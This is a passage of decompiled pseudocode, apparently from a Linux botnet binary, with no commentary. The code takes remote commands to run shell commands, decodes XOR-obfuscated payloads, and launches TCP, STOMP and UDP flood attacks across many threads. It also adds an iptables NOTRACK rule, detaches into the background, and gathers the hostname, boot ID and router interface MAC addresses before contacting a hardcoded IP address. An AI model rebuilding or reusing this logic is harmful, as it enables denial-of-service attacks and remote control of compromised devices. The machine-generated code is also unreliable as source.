          if (uVar11 - 0x61 < 0x1a) {
            uVar21 = uVar11 - 0x47;
            goto LAB_01004ec0;
          }
          if (uVar11 - 0x30 < 10) {
            uVar21 = uVar11 + 4;
            goto LAB_01004ec0;
          }
          if (uVar11 == 0x2b) {
            uVar21 = 0x3e;
            goto LAB_01004ec0;
          }
          if (uVar11 == 0x2f) {
            uVar21 = 0x3f;
            goto LAB_01004ec0;
          }
        }
        pbVar25 = pbVar25 + 1;
        bVar20 = *pbVar25;
        if (bVar20 == 0) break;
      } while( true );
    }
    uVar18 = uVar29 & 0xffffffff;
    if ((int)uVar29 < 1) {
      uVar18 = 0;
    }
    goto LAB_010052fe;
  }
  iVar6 = FUN_01015b10(uVar14,"enc64");
  if ((uVar23 != 1) && (iVar6 == 0)) {
    iStack_16054 = 7;
    uStack_1605c = 1;
    uVar23 = 0;
    uVar29 = 0;
    bVar20 = *apbStack_16360[0];
    iVar6 = -8;
    pbVar25 = apbStack_16360[0];
joined_r0x01004f55:
    if (bVar20 != 0) {
      do {
        uVar11 = (uint)bVar20;
        if (uVar11 == 0x3d) break;
        uVar21 = uVar11 - 0x41;
        if (uVar21 < 0x1a) {
LAB_01004faa:
          uVar23 = uVar23 << 6 | uVar21;
          if (iVar6 < -6) goto LAB_01004f5c;
          if (uVar29 < 0x1fff) {
            abStack_16040[uVar29] = (byte)(uVar23 >> ((byte)(iVar6 + 6) & 0x1f));
            uVar29 = uVar29 + 1;
          }
          iVar6 = iVar6 + -2;
        }
        else {
          if (uVar11 - 0x61 < 0x1a) {
            uVar21 = uVar11 - 0x47;
            goto LAB_01004faa;
          }
          if (uVar11 - 0x30 < 10) {
            uVar21 = uVar11 + 4;
            goto LAB_01004faa;
          }
          if (uVar11 == 0x2b) {
            uVar21 = 0x3e;
            goto LAB_01004faa;
          }
          if (uVar11 == 0x2f) {
            uVar21 = 0x3f;
            goto LAB_01004faa;
          }
        }
        pbVar25 = pbVar25 + 1;
        bVar20 = *pbVar25;
        if (bVar20 == 0) break;
      } while( true );
    }
    iVar6 = 0x2545f491;
    iVar7 = -0x7a143595;
    iVar8 = -0x61c88647;
    puVar27 = &DAT_01000f3b;
    uVar18 = 3;
    lVar13 = 0;
    do {
      iVar8 = iVar8 * 0x19660d + 0x3c6ef35f;
      iVar7 = iVar7 * 0x41c64e6d + 0x3039;
      iVar6 = iVar6 * 0x343fd + 0x269ec3;
      *(byte *)((long)auStack_163a8 + lVar13) =
           (byte)((uint)iVar6 >> 8) ^ (byte)((uint)iVar7 >> 0x10) ^ (byte)((uint)iVar8 >> 0x18) ^
           puVar27[(uVar18 / 0xe) * -0xe];
      lVar13 = lVar13 + 1;
      puVar27 = puVar27 + 5;
      uVar18 = uVar18 + 5;
    } while (lVar13 != 0xe);
    uVar23 = (uint)uVar29;
    uVar18 = 0;
    if (0 < (int)uVar23) {
      uVar18 = uVar29 & 0xffffffff;
    }
    uStack_1639a = 0;
    uVar11 = FUN_01015b50(auStack_163a8);
    if ((0 < (int)uVar11) && (0 < (int)uVar23)) {
      if ((uVar29 & 0xffffffff) == 1) {
        uVar26 = 0;
      }
      else {
        uVar26 = 0;
        do {
          abStack_16040[uVar26] =
               abStack_16040[uVar26] ^
               *(byte *)((long)auStack_163a8 + (uVar26 & 0xffffffff) % (ulong)uVar11);
          abStack_16040[uVar26 + 1] =
               abStack_16040[uVar26 + 1] ^
               *(byte *)((long)auStack_163a8 + (ulong)((int)uVar26 + 1) % (ulong)uVar11);
          uVar26 = uVar26 + 2;
        } while ((uVar29 & 0xffffffff) - (ulong)(uVar23 & 1) != uVar26);
      }
      if ((ulong)(uVar23 & 1) != 0) {
        abStack_16040[uVar26] =
             abStack_16040[uVar26] ^
             *(byte *)((long)auStack_163a8 + (uVar26 & 0xffffffff) % (ulong)uVar11);
      }
    }
LAB_010052fe:
    abStack_16040[uVar18] = 0;
    goto LAB_01005306;
  }
  iVar6 = FUN_01015b10(uVar14,"start");
  if (((2 < uVar23) && (iVar6 == 0)) &&
     (iVar7 = FUN_01015b10(apbStack_16360[0],"shell"), iVar7 == 0)) {
    iStack_16054 = 7;
    uStack_1605c = 1;
    FUN_01012d14(abStack_16040,0x2000,&DAT_0100066d,apbStack_16360[1]);
    if (3 < uVar23) {
      uVar29 = 2;
      do {
        lVar13 = FUN_01015b50(abStack_16040);
        FUN_01015ce0(abStack_16040," ",0x1fff - lVar13);
        pbVar25 = apbStack_16360[uVar29];
        lVar13 = FUN_01015b50(abStack_16040);
        FUN_01015ce0(abStack_16040,pbVar25,0x1fff - lVar13);
        uVar29 = uVar29 + 1;
      } while (uVar18 != uVar29);
    }
LAB_01005306:
    if (abStack_16040[0] != 0) {
      FUN_010084c0(abStack_16040);
    }
    goto LAB_01004bd3;
  }
  iVar7 = FUN_01015b10(uVar14,"shell");
  pbVar25 = apbStack_16360[0];
  if ((uVar23 != 1) && (iVar7 == 0)) {
    iStack_16054 = 7;
    uStack_1605c = 1;
    FUN_01012d14(abStack_16040,0x2000,&DAT_0100066d,apbStack_16360[0]);
    if (2 < uVar23) {
      uVar29 = 1;
      do {
        lVar13 = FUN_01015b50(abStack_16040);
        FUN_01015ce0(abStack_16040," ",0x1fff - lVar13);
        pbVar25 = apbStack_16360[uVar29];
        lVar13 = FUN_01015b50(abStack_16040);
        FUN_01015ce0(abStack_16040,pbVar25,0x1fff - lVar13);
        uVar29 = uVar29 + 1;
      } while (uVar18 != uVar29);
    }
    goto LAB_01005306;
  }
  if ((uVar23 < 8) || (iVar6 != 0)) goto LAB_01004bd3;
  iVar6 = FUN_01015b10(apbStack_16360[0],&DAT_01000699);
  if (iVar6 == 0) {
    iVar6 = 0;
  }
  else {
    iVar6 = FUN_01015b10(pbVar25,&DAT_01000851);
    if (iVar6 == 0) {
      iVar6 = 1;
    }
    else {
      iVar7 = FUN_01015b10(pbVar25,"tcp");
      iVar6 = 4;
      if (((iVar7 != 0) && (iVar7 = FUN_01015b10(pbVar25,"tcp_conn"), iVar7 != 0)) &&
         (iVar7 = FUN_01015b10(pbVar25,"tcp_short"), iVar7 != 0)) {
        iVar6 = FUN_01015b10(pbVar25,"stomp");
        if (iVar6 == 0) {
          iVar6 = 8;
        }
        else {
          iVar6 = FUN_01015b10(pbVar25,&DAT_0100067d);
          if (iVar6 == 0) {
            iVar6 = 5;
          }
          else {
            iVar7 = FUN_01015b10(pbVar25,"udp-ovh");
            iVar6 = 6;
            if ((iVar7 != 0) && (iVar7 = FUN_01015b10(pbVar25,"udp_ovh"), iVar7 != 0))
            goto LAB_01004bd3;
          }
        }
      }
    }
  }
  iStack_16054 = iVar6;
  FUN_01012d14(&lStack_16168,0x100,&DAT_0100066d,apbStack_16360[1]);
  sVar5 = FUN_01014ff9(apbStack_16360[2]);
  sStack_16068 = sVar5;
  iVar6 = FUN_01014ff9(apbStack_16360[3]);
  iStack_16064 = iVar6;
  uStack_16060 = FUN_01014ff9(apbStack_16360[4]);
  uVar23 = FUN_01014ff9(apbStack_16360[5]);
  uStack_1605c = uVar23;
  uStack_16058 = FUN_01014ff9(uStack_16330);
  if (sVar5 == 0) {
    sStack_16068 = 0x50;
  }
  iVar7 = -1;
  if ((iVar6 < -1) || (iVar7 = 0xffff, 0xffff < iVar6)) {
    iStack_16064 = iVar7;
  }
  if (uVar23 == 0) {
    uVar11 = 1;
  }
  else {
    uVar11 = 0x200;
    if (uVar23 < 0x201) {
      uVar11 = uStack_1605c;
    }
  }
  uStack_1605c = uVar11;
  uVar23 = 0;
  switch(iStack_16054) {
  case 0:
  case 1:
    uVar23 = 0x3c;
    if ((uStack_16058 < 0x3c) || (uVar23 = 0x5b4, 0x5b4 < uStack_16058))
    goto switchD_010054c4_caseD_2;
    break;
  case 3:
  case 4:
    goto joined_r0x01005505;
  case 5:
  case 6:
    uVar23 = 0x40;
    if (7 < uStack_16058) goto switchD_010054c4_caseD_8;
  default:
switchD_010054c4_caseD_2:
    uStack_16058 = uVar23;
    break;
  case 8:
switchD_010054c4_caseD_8:
joined_r0x01005505:
    uVar23 = 0x578;
    if (0x578 < uStack_16058) goto switchD_010054c4_caseD_2;
  }
  if (DAT_0101f380 != 0) {
    FUN_01008070();
  }
  FUN_01017355(&DAT_0102f3d0);
  DAT_010293b8 = 0;
  iVar6 = FUN_01008180(&lStack_16168,&DAT_010293b8);
  sVar5 = sStack_16068;
  uVar10 = DAT_010293b8;
  if (-1 < iVar6) {
    uVar28 = 0;
    iVar6 = FUN_01011063(2,0);
    if (-1 < iVar6) {
      uStack_14030 = 0;
      uStack_14038 = CONCAT62(uStack_14038._2_6_,2);
      uVar4 = FUN_01010cf1(sVar5);
      uStack_14038._0_4_ = CONCAT22(uVar4,(undefined2)uStack_14038);
      uStack_14038 = CONCAT44(uVar10,(undefined4)uStack_14038);
      iVar7 = FUN_01010c55(iVar6,&uStack_14038);
      uVar28 = 0;
      if (iVar7 == 0) {
        auStack_163a8[0] = 0x10;
        iVar7 = FUN_01010c8a(iVar6,&uStack_16368,auStack_163a8);
        uVar28 = 0;
        if (iVar7 == 0) {
          uVar28 = uStack_16368._4_4_;
        }
      }
      FUN_01017e5f(iVar6);
    }
    DAT_010293bc = uVar28;
    FUN_01003568(&DAT_0101f268,&lStack_16168,0x2128);
    DAT_0101f380 = 1;
    _DAT_0101f384 = 0;
    DAT_0101f388 = FUN_01017d94();
    DAT_010293c0 = 0;
    if (iStack_16054 == 6) {
      if (DAT_0102f3f8 == 0) {
        uVar23 = FUN_01017d94();
        iVar6 = FUN_01017fb6();
        DAT_0102f3f8 = iVar6 << 0x10 ^ uVar23;
      }
      DAT_0102f3f8 = DAT_0102f3f8 * 0x41c64e6d + 0x3039;
      DAT_010293c4 = DAT_0102f3f8 >> 8 & 0xffff | 0x100;
      FUN_01012d14(&uStack_14038,0xc0,
                   "iptables -t raw -I OUTPUT -m mark --mark 0x%x -j NOTRACK 2>/dev/null");
      FUN_010084c0(&uStack_14038);
      DAT_0101a1a4 = 0;
      iVar6 = FUN_010169d7(&DAT_010293c8,0,FUN_01008620,0);
      if (iVar6 == 0) {
        FUN_0101716a(DAT_010293c8);
      }
    }
    uVar23 = uStack_1605c;
    if (0x1ff < uStack_1605c) {
      uVar23 = 0x200;
    }
    FUN_010166a6(&uStack_14038);
    FUN_0101670a(&uStack_14038);
    puVar32 = &DAT_0102e3d0;
    puVar31 = &DAT_010293d0;
    uVar11 = 0;
    uVar29 = 0;
    do {
      uVar21 = FUN_01017d94();
      iVar6 = FUN_01017fb6();
      uVar21 = uVar21 ^ uVar11 ^ iVar6 << 0x10;
      *puVar31 = (int)uVar29;
      *(undefined **)(puVar31 + 2) = &DAT_0101f268;
      if (uVar21 == 0) {
        uVar21 = 0x9e3779b9;
      }
      *(undefined8 *)(puVar31 + 4) = 0;
      *(undefined8 *)(puVar31 + 6) = 0;
      puVar31[8] = uVar21;
      iVar6 = FUN_010169d7(puVar32,&uStack_14038,FUN_01008850,puVar31);
      if (iVar6 != 0) break;
      DAT_010293c0 = DAT_010293c0 + 1;
      uVar29 = uVar29 + 1;
      puVar32 = puVar32 + 1;
      puVar31 = puVar31 + 10;
      uVar11 = uVar11 + 0x9e3779b1;
    } while (uVar23 + (uVar23 == 0) != uVar29);
  }
  FUN_01017719(&DAT_0102f3d0);
LAB_01004bd3:
  bVar1 = bVar3;
  pcVar30 = puVar15 + 1;
  goto LAB_01004bdd;
LAB_01004e54:
  pbVar25 = pbVar25 + 1;
  bVar20 = *pbVar25;
  iVar6 = iVar6 + 6;
  goto joined_r0x01004db3;
LAB_01004f5c:
  pbVar25 = pbVar25 + 1;
  bVar20 = *pbVar25;
  iVar6 = iVar6 + 6;
  goto joined_r0x01004f55;
}

// ---- FUN_01006380 @ 01006380 ----

void FUN_01006380(undefined8 param_1,long param_2)

{
  code *pcVar1;
  int iVar2;
  uint uVar3;
  
  iVar2 = FUN_010113ab();
  if (iVar2 != 0) {
    return;
  }
  FUN_0101805b();
  uVar3 = FUN_0100dc56("/dev/null",2);
  if (-1 < (int)uVar3) {
    FUN_01017ec1(uVar3,0);
    FUN_01017ec1(uVar3,1);
    FUN_01017ec1(uVar3,2);
    if (2 < uVar3) {
      FUN_01017e5f(uVar3);
    }
  }
  if (param_2 == 0) {
    FUN_0101111d(param_1,param_1,0);
    FUN_01017e0a(0);
  }
  FUN_0101111d();
  FUN_01017e0a(0);
  pcVar1 = (code *)swi(3);
  (*pcVar1)();
  return;
}

// ---- FUN_01006410 @ 01006410 ----

uint FUN_01006410(void)

{
  byte bVar1;
  undefined2 uVar2;
  int iVar3;
  uint uVar4;
  uint uVar5;
  undefined1 *puVar6;
  ulong uVar7;
  long lVar8;
  int *piVar9;
  long lVar10;
  undefined8 uVar11;
  byte *pbVar12;
  int iVar13;
  ulong uVar14;
  int iVar15;
  undefined *puVar16;
  undefined1 auVar17 [16];
  undefined1 auVar18 [16];
  undefined1 auVar19 [16];
  undefined1 auVar20 [16];
  undefined1 auVar21 [16];
  undefined1 auVar22 [16];
  undefined1 auVar23 [16];
  undefined1 auVar24 [16];
  undefined1 auVar25 [16];
  undefined1 auVar26 [16];
  undefined1 auVar27 [16];
  undefined1 auVar28 [16];
  int local_684;
  undefined4 local_680;
  undefined4 local_67c;
  undefined4 local_678;
  undefined4 local_674;
  undefined4 local_670;
  undefined4 local_66c;
  undefined1 local_668 [16];
  undefined1 local_658 [16];
  undefined1 local_648 [16];
  undefined1 local_638 [16];
  undefined1 local_628 [16];
  undefined1 local_618 [16];
  undefined1 local_608 [16];
  undefined1 local_5f8 [16];
  undefined1 local_5e8 [4];
  undefined4 uStack_5e4;
  undefined8 uStack_5e0;
  undefined1 local_5d8 [16];
  undefined1 local_5c8 [16];
  undefined1 local_5b8 [16];
  undefined8 local_5a8;
  undefined8 local_5a0;
  undefined8 local_598;
  undefined8 local_590;
  undefined1 local_588 [16];
  undefined1 local_578 [16];
  undefined1 local_568 [16];
  undefined1 local_558 [16];
  undefined1 local_548 [16];
  undefined1 local_538 [16];
  undefined1 local_528 [16];
  undefined1 local_518 [16];
  undefined1 local_508 [16];
  undefined1 local_4f8 [16];
  undefined1 local_4e8 [16];
  undefined1 local_4d8 [16];
  undefined1 local_4c8 [16];
  undefined1 local_4b8 [16];
  undefined1 local_4a8 [16];
  undefined1 local_498 [16];
  undefined1 local_488 [16];
  undefined1 local_478 [16];
  undefined1 local_468 [16];
  undefined1 local_458 [16];
  undefined1 local_448 [16];
  undefined1 local_438 [16];
  undefined1 local_428 [16];
  undefined1 local_418 [16];
  undefined1 local_408 [16];
  undefined1 local_3f8 [16];
  undefined1 local_3e8 [16];
  undefined1 local_3d8 [16];
  undefined1 local_3c8 [16];
  byte local_238;
  byte local_237 [519];
  
  local_680 = 0;
  iVar3 = FUN_01008180("64.89.163.173",&local_680);
  if (iVar3 < 0) {
    return 0xffffffff;
  }
  local_3c8 = (undefined1  [16])0x0;
  local_3d8 = (undefined1  [16])0x0;
  local_3e8 = (undefined1  [16])0x0;
  local_3f8 = (undefined1  [16])0x0;
  local_408 = (undefined1  [16])0x0;
  local_418 = (undefined1  [16])0x0;
  local_428 = (undefined1  [16])0x0;
  local_438 = (undefined1  [16])0x0;
  FUN_01017f5a(local_438);
  bVar1 = local_438[0];
  if (local_438[0] == 0) {
    local_438._0_7_ = 0x726574000000;
    local_438._0_4_ = 0x74756f72;
    bVar1 = 0x72;
  }
  uVar7 = 1;
  do {
    uVar14 = uVar7;
    if ((((byte)(bVar1 - 0x30) < 10) || ((byte)((bVar1 & 0xdf) + 0xbf) < 0x1a)) ||
       ((bVar1 - 0x2d < 0x33 && ((0x4000000000003U >> ((ulong)(bVar1 - 0x2d) & 0x3f) & 1) != 0)))) {
      local_548[uVar14 + 0xf] = bVar1;
      bVar1 = local_438[uVar14];
    }
    else {
      local_548[uVar14 + 0xf] = 0x5f;
      bVar1 = local_438[uVar14];
    }
  } while ((bVar1 != 0) && (uVar7 = uVar14 + 1, uVar14 < 0x7f));
  local_538[uVar14] = 0;
  local_558 = (undefined1  [16])0x0;
  local_568 = (undefined1  [16])0x0;
  local_578 = (undefined1  [16])0x0;
  local_588 = (undefined1  [16])0x0;
  iVar3 = FUN_0100dc56("/proc/sys/kernel/random/boot_id",0);
  if (-1 < iVar3) {
    uVar4 = FUN_01017ff9(iVar3,local_588,0x3f);
    FUN_01017e5f(iVar3);
    if (0 < (int)uVar4) {
      local_588[uVar4] = 0;
    }
  }
  local_5b8 = (undefined1  [16])0x0;
  local_5c8 = (undefined1  [16])0x0;
  local_5d8 = (undefined1  [16])0x0;
  _local_5e8 = (undefined1  [16])0x0;
  FUN_01012d14(&local_238,0x200,"/sys/class/net/%s/address",&DAT_01000c48);
  iVar3 = FUN_0100dc56(&local_238,0);
  if (iVar3 < 0) {
LAB_010066ad:
    FUN_01012d14(&local_238,0x200,"/sys/class/net/%s/address","wlan0");
    iVar3 = FUN_0100dc56(&local_238,0);
    if (-1 < iVar3) {
      uVar4 = FUN_01017ff9(iVar3,local_668,0x3f);
      FUN_01017e5f(iVar3);
      if (0 < (int)uVar4) {
        local_668[uVar4] = 0;
        puVar6 = (undefined1 *)FUN_01015930(local_668,10);
        if (puVar6 != (undefined1 *)0x0) {
          *puVar6 = 0;
        }
        uVar7 = FUN_01015b50(local_668);
        if (10 < uVar7) {
          auVar18[0] = -(local_668[0] == '0');
          auVar18[1] = -(local_668[1] == '0');
          auVar18[2] = -(local_668[2] == ':');
          auVar18[3] = -(local_668[3] == '0');
          auVar18[4] = -(local_668[4] == '0');
          auVar18[5] = -(local_668[5] == ':');
          auVar18[6] = -(local_668[6] == '0');
          auVar18[7] = -(local_668[7] == '0');
          auVar18[8] = -(local_668[8] == ':');
          auVar18[9] = -(local_668[9] == '0');
          auVar18[10] = -(local_668[10] == '0');
          auVar18[0xb] = -(local_668[0xb] == ':');
          auVar18[0xc] = -(local_668[0xc] == '0');
          auVar18[0xd] = -(local_668[0xd] == '0');
          auVar18[0xe] = -(local_668[0xe] == ':');
          auVar18[0xf] = -(local_668[0xf] == '0');
          auVar24[0] = -(local_658[0] == DAT_01000250);
          auVar24[1] = -(local_658[1] == UNK_01000251);
          auVar24[2] = -(UNK_01000252 == '\0');
          auVar24[3] = -(UNK_01000253 == '\0');
          auVar24[4] = -(UNK_01000254 == '\0');
          auVar24[5] = -(UNK_01000255 == '\0');
          auVar24[6] = -(UNK_01000256 == '\0');
          auVar24[7] = -(UNK_01000257 == '\0');
          auVar24[8] = -(UNK_01000258 == '\0');
          auVar24[9] = -(UNK_01000259 == '\0');
          auVar24[10] = -(UNK_0100025a == '\0');
          auVar24[0xb] = -(UNK_0100025b == '\0');
          auVar24[0xc] = -(UNK_0100025c == '\0');
          auVar24[0xd] = -(UNK_0100025d == '\0');
          auVar24[0xe] = -(UNK_0100025e == '\0');
          auVar24[0xf] = -(UNK_0100025f == '\0');
          auVar24 = auVar24 & auVar18;
          if ((ushort)((ushort)(SUB161(auVar24 >> 7,0) & 1) |
                       (ushort)(SUB161(auVar24 >> 0xf,0) & 1) << 1 |
                       (ushort)(SUB161(auVar24 >> 0x17,0) & 1) << 2 |
                       (ushort)(SUB161(auVar24 >> 0x1f,0) & 1) << 3 |
                       (ushort)(SUB161(auVar24 >> 0x27,0) & 1) << 4 |
                       (ushort)(SUB161(auVar24 >> 0x2f,0) & 1) << 5 |
                       (ushort)(SUB161(auVar24 >> 0x37,0) & 1) << 6 |
                       (ushort)(SUB161(auVar24 >> 0x3f,0) & 1) << 7 |
                       (ushort)(SUB161(auVar24 >> 0x47,0) & 1) << 8 |
                       (ushort)(SUB161(auVar24 >> 0x4f,0) & 1) << 9 |
                       (ushort)(SUB161(auVar24 >> 0x57,0) & 1) << 10 |
                       (ushort)(SUB161(auVar24 >> 0x5f,0) & 1) << 0xb |
                       (ushort)(SUB161(auVar24 >> 0x67,0) & 1) << 0xc |
                       (ushort)(SUB161(auVar24 >> 0x6f,0) & 1) << 0xd |
                       (ushort)(SUB161(auVar24 >> 0x77,0) & 1) << 0xe |
                      (ushort)(byte)(auVar24[0xf] >> 7) << 0xf) != 0xffff) goto LAB_010069a5;
        }
      }
    }
    FUN_01012d14(&local_238,0x200,"/sys/class/net/%s/address",&DAT_01000c3e);
    iVar3 = FUN_0100dc56(&local_238,0);
    if (-1 < iVar3) {
      uVar4 = FUN_01017ff9(iVar3,local_668,0x3f);
      FUN_01017e5f(iVar3);
      if (0 < (int)uVar4) {
        local_668[uVar4] = 0;
        puVar6 = (undefined1 *)FUN_01015930(local_668,10);
        if (puVar6 != (undefined1 *)0x0) {
          *puVar6 = 0;
        }
        uVar7 = FUN_01015b50(local_668);
        if (10 < uVar7) {
          auVar19[0] = -(local_668[0] == '0');
          auVar19[1] = -(local_668[1] == '0');
          auVar19[2] = -(local_668[2] == ':');
          auVar19[3] = -(local_668[3] == '0');
          auVar19[4] = -(local_668[4] == '0');
          auVar19[5] = -(local_668[5] == ':');
          auVar19[6] = -(local_668[6] == '0');
          auVar19[7] = -(local_668[7] == '0');
          auVar19[8] = -(local_668[8] == ':');
          auVar19[9] = -(local_668[9] == '0');
          auVar19[10] = -(local_668[10] == '0');
          auVar19[0xb] = -(local_668[0xb] == ':');
          auVar19[0xc] = -(local_668[0xc] == '0');
          auVar19[0xd] = -(local_668[0xd] == '0');
          auVar19[0xe] = -(local_668[0xe] == ':');
          auVar19[0xf] = -(local_668[0xf] == '0');
          auVar25[0] = -(local_658[0] == DAT_01000250);
          auVar25[1] = -(local_658[1] == UNK_01000251);
          auVar25[2] = -(UNK_01000252 == '\0');
          auVar25[3] = -(UNK_01000253 == '\0');
          auVar25[4] = -(UNK_01000254 == '\0');
          auVar25[5] = -(UNK_01000255 == '\0');
          auVar25[6] = -(UNK_01000256 == '\0');
          auVar25[7] = -(UNK_01000257 == '\0');
          auVar25[8] = -(UNK_01000258 == '\0');
          auVar25[9] = -(UNK_01000259 == '\0');
          auVar25[10] = -(UNK_0100025a == '\0');
          auVar25[0xb] = -(UNK_0100025b == '\0');
          auVar25[0xc] = -(UNK_0100025c == '\0');
          auVar25[0xd] = -(UNK_0100025d == '\0');
          auVar25[0xe] = -(UNK_0100025e == '\0');
          auVar25[0xf] = -(UNK_0100025f == '\0');
          auVar25 = auVar25 & auVar19;
          if ((ushort)((ushort)(SUB161(auVar25 >> 7,0) & 1) |
                       (ushort)(SUB161(auVar25 >> 0xf,0) & 1) << 1 |
                       (ushort)(SUB161(auVar25 >> 0x17,0) & 1) << 2 |
                       (ushort)(SUB161(auVar25 >> 0x1f,0) & 1) << 3 |
                       (ushort)(SUB161(auVar25 >> 0x27,0) & 1) << 4 |
                       (ushort)(SUB161(auVar25 >> 0x2f,0) & 1) << 5 |
                       (ushort)(SUB161(auVar25 >> 0x37,0) & 1) << 6 |
                       (ushort)(SUB161(auVar25 >> 0x3f,0) & 1) << 7 |
                       (ushort)(SUB161(auVar25 >> 0x47,0) & 1) << 8 |
                       (ushort)(SUB161(auVar25 >> 0x4f,0) & 1) << 9 |
                       (ushort)(SUB161(auVar25 >> 0x57,0) & 1) << 10 |
                       (ushort)(SUB161(auVar25 >> 0x5f,0) & 1) << 0xb |
                       (ushort)(SUB161(auVar25 >> 0x67,0) & 1) << 0xc |
                       (ushort)(SUB161(auVar25 >> 0x6f,0) & 1) << 0xd |
                       (ushort)(SUB161(auVar25 >> 0x77,0) & 1) << 0xe |
                      (ushort)(byte)(auVar25[0xf] >> 7) << 0xf) != 0xffff) goto LAB_010069a5;
        }
      }
    }
    FUN_01012d14(&local_238,0x200,"/sys/class/net/%s/address","br-lan");
    iVar3 = FUN_0100dc56(&local_238,0);
    if (-1 < iVar3) {
      uVar4 = FUN_01017ff9(iVar3,local_668,0x3f);
      FUN_01017e5f(iVar3);
      if (0 < (int)uVar4) {
        local_668[uVar4] = 0;
        puVar6 = (undefined1 *)FUN_01015930(local_668,10);
        if (puVar6 != (undefined1 *)0x0) {
          *puVar6 = 0;
        }
        uVar7 = FUN_01015b50(local_668);
        if (10 < uVar7) {
          auVar20[0] = -(local_668[0] == '0');
          auVar20[1] = -(local_668[1] == '0');
          auVar20[2] = -(local_668[2] == ':');
          auVar20[3] = -(local_668[3] == '0');
          auVar20[4] = -(local_668[4] == '0');
          auVar20[5] = -(local_668[5] == ':');
          auVar20[6] = -(local_668[6] == '0');
          auVar20[7] = -(local_668[7] == '0');
          auVar20[8] = -(local_668[8] == ':');
          auVar20[9] = -(local_668[9] == '0');
          auVar20[10] = -(local_668[10] == '0');
          auVar20[0xb] = -(local_668[0xb] == ':');
          auVar20[0xc] = -(local_668[0xc] == '0');
          auVar20[0xd] = -(local_668[0xd] == '0');
          auVar20[0xe] = -(local_668[0xe] == ':');
          auVar20[0xf] = -(local_668[0xf] == '0');
          auVar26[0] = -(local_658[0] == DAT_01000250);
          auVar26[1] = -(local_658[1] == UNK_01000251);
          auVar26[2] = -(UNK_01000252 == '\0');
          auVar26[3] = -(UNK_01000253 == '\0');
          auVar26[4] = -(UNK_01000254 == '\0');
          auVar26[5] = -(UNK_01000255 == '\0');
          auVar26[6] = -(UNK_01000256 == '\0');
          auVar26[7] = -(UNK_01000257 == '\0');
          auVar26[8] = -(UNK_01000258 == '\0');
          auVar26[9] = -(UNK_01000259 == '\0');
          auVar26[10] = -(UNK_0100025a == '\0');
          auVar26[0xb] = -(UNK_0100025b == '\0');
          auVar26[0xc] = -(UNK_0100025c == '\0');
          auVar26[0xd] = -(UNK_0100025d == '\0');
          auVar26[0xe] = -(UNK_0100025e == '\0');
          auVar26[0xf] = -(UNK_0100025f == '\0');
          auVar26 = auVar26 & auVar20;
          if ((ushort)((ushort)(SUB161(auVar26 >> 7,0) & 1) |
                       (ushort)(SUB161(auVar26 >> 0xf,0) & 1) << 1 |
                       (ushort)(SUB161(auVar26 >> 0x17,0) & 1) << 2 |
                       (ushort)(SUB161(auVar26 >> 0x1f,0) & 1) << 3 |
                       (ushort)(SUB161(auVar26 >> 0x27,0) & 1) << 4 |
                       (ushort)(SUB161(auVar26 >> 0x2f,0) & 1) << 5 |
                       (ushort)(SUB161(auVar26 >> 0x37,0) & 1) << 6 |
                       (ushort)(SUB161(auVar26 >> 0x3f,0) & 1) << 7 |
                       (ushort)(SUB161(auVar26 >> 0x47,0) & 1) << 8 |
                       (ushort)(SUB161(auVar26 >> 0x4f,0) & 1) << 9 |
                       (ushort)(SUB161(auVar26 >> 0x57,0) & 1) << 10 |
                       (ushort)(SUB161(auVar26 >> 0x5f,0) & 1) << 0xb |
                       (ushort)(SUB161(auVar26 >> 0x67,0) & 1) << 0xc |
                       (ushort)(SUB161(auVar26 >> 0x6f,0) & 1) << 0xd |
                       (ushort)(SUB161(auVar26 >> 0x77,0) & 1) << 0xe |
                      (ushort)(byte)(auVar26[0xf] >> 7) << 0xf) != 0xffff) goto LAB_010069a5;
        }
      }
    }
    FUN_01012d14(&local_238,0x200,"/sys/class/net/%s/address",&DAT_01000c31);
    iVar3 = FUN_0100dc56(&local_238,0);
    if (-1 < iVar3) {
      uVar4 = FUN_01017ff9(iVar3,local_668,0x3f);
      FUN_01017e5f(iVar3);
      if (0 < (int)uVar4) {
        local_668[uVar4] = 0;
        puVar6 = (undefined1 *)FUN_01015930(local_668,10);
        if (puVar6 != (undefined1 *)0x0) {
          *puVar6 = 0;
        }
        uVar7 = FUN_01015b50(local_668);
        if (10 < uVar7) {
          auVar21[0] = -(local_668[0] == '0');
          auVar21[1] = -(local_668[1] == '0');
          auVar21[2] = -(local_668[2] == ':');
          auVar21[3] = -(local_668[3] == '0');
          auVar21[4] = -(local_668[4] == '0');
          auVar21[5] = -(local_668[5] == ':');
          auVar21[6] = -(local_668[6] == '0');
          auVar21[7] = -(local_668[7] == '0');
          auVar21[8] = -(local_668[8] == ':');
          auVar21[9] = -(local_668[9] == '0');
          auVar21[10] = -(local_668[10] == '0');
          auVar21[0xb] = -(local_668[0xb] == ':');
          auVar21[0xc] = -(local_668[0xc] == '0');
          auVar21[0xd] = -(local_668[0xd] == '0');
          auVar21[0xe] = -(local_668[0xe] == ':');
          auVar21[0xf] = -(local_668[0xf] == '0');
          auVar27[0] = -(local_658[0] == DAT_01000250);
          auVar27[1] = -(local_658[1] == UNK_01000251);
          auVar27[2] = -(UNK_01000252 == '\0');
          auVar27[3] = -(UNK_01000253 == '\0');
          auVar27[4] = -(UNK_01000254 == '\0');
          auVar27[5] = -(UNK_01000255 == '\0');
          auVar27[6] = -(UNK_01000256 == '\0');
          auVar27[7] = -(UNK_01000257 == '\0');
          auVar27[8] = -(UNK_01000258 == '\0');
          auVar27[9] = -(UNK_01000259 == '\0');
          auVar27[10] = -(UNK_0100025a == '\0');
          auVar27[0xb] = -(UNK_0100025b == '\0');
          auVar27[0xc] = -(UNK_0100025c == '\0');
          auVar27[0xd] = -(UNK_0100025d == '\0');
          auVar27[0xe] = -(UNK_0100025e == '\0');
          auVar27[0xf] = -(UNK_0100025f == '\0');
          auVar27 = auVar27 & auVar21;
          if ((ushort)((ushort)(SUB161(auVar27 >> 7,0) & 1) |
                       (ushort)(SUB161(auVar27 >> 0xf,0) & 1) << 1 |
                       (ushort)(SUB161(auVar27 >> 0x17,0) & 1) << 2 |
                       (ushort)(SUB161(auVar27 >> 0x1f,0) & 1) << 3 |
                       (ushort)(SUB161(auVar27 >> 0x27,0) & 1) << 4 |
                       (ushort)(SUB161(auVar27 >> 0x2f,0) & 1) << 5 |
                       (ushort)(SUB161(auVar27 >> 0x37,0) & 1) << 6 |
                       (ushort)(SUB161(auVar27 >> 0x3f,0) & 1) << 7 |
                       (ushort)(SUB161(auVar27 >> 0x47,0) & 1) << 8 |
                       (ushort)(SUB161(auVar27 >> 0x4f,0) & 1) << 9 |
